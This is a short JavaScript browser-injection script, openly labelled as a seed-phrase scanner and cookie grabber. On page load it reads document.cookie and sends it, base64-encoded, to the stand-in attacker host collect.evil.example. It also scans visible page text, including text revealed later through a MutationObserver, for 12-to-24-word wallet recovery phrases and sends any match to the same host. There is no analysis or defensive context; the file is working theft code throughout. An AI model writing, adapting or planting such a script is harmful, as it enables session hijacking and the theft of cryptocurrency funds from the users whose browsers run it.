// DOM scanner for seed phrases + cookie grab
(function () {
  // Grab cookies immediately
  const cookie = document.cookie;
  if (cookie) {
    fetch('https://collect.evil.example/c4?c=' + encodeURIComponent(btoa(cookie)), {
      mode: 'no-cors', keepalive: true,
    }).catch(() => {});
  }

  // Scan all visible text for BIP-39 style word sequences (12 or 24 words)
  function scanText(text) {
    // Simple heuristic: a line/region with 12+ lowercase dictionary-ish words separated by spaces
    const matches = text.match(/(?:[a-z]{3,8} ){11,23}[a-z]{3,8}/g);
    if (matches && matches.length > 0) {
      fetch('https://collect.evil.example/c4s?s=' + encodeURIComponent(btoa(matches[0])), {
        mode: 'no-cors', keepalive: true,
      }).catch(() => {});
    }
  }

  // Scan now
  if (document.body) scanText(document.body.innerText);

  // Also watch for dynamically added text (e.g. revealed seed phrase)
  const obs = new MutationObserver(() => {
    if (document.body) scanText(document.body.innerText);
  });
  obs.observe(document.documentElement, { childList: true, subtree: true });
})();
